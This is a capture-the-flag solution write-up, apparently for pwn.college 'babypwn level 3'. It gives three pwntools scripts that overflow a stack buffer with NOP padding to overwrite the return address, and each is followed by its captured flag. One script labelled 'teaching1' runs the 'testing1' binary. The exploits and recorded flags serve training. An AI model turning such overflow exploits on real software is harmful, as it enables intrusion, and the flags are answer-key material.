## Solution
<details>
  <summary><b>teaching1</b></summary>

```python
from pwn import *

p = process("/babypwn_level3_testing1")
p.sendline("80")
p.sendline(b"\x90" * 72 + p64(0x400fca))
print(p.recvall().decode())
```
```bash
ctf@babypwn_level3_teaching1:~$ python3 babypwn.py
# pwn_college{e22e23168c0bd5447bd5e87e01d01daa072c6dbf}
```
</details>
<details>
  <summary><b>testing1</b></summary>

```python
from pwn import *

p = process("/babypwn_level3_testing1")
p.sendline("112")
p.sendline(b"\x90" * 104 + p64(0x4008d4))
print(p.recvall().decode())
```
```bash
ctf@babypwn_level3_testing1:~$ python3 babypwn.py
# pwn_college{d0a6465bde4ba05d3c9e5092db5eb3cd068bf165}
```
</details>

<details>
  <summary><b>testing2</b></summary>

```python
from pwn import *

p = process("/babypwn_level3_testing2")
p.sendline("48")
p.sendline(b"\x90" * 40 + p64(0x4008ce))
print(p.recvall().decode())
```
```bash
ctf@babypwn_level3_testing2:~$ python3 babypwn.py
# pwn_college{4a9c14cdd82a6bdbf99c99cfd2342a2a2476204e}
```
</details>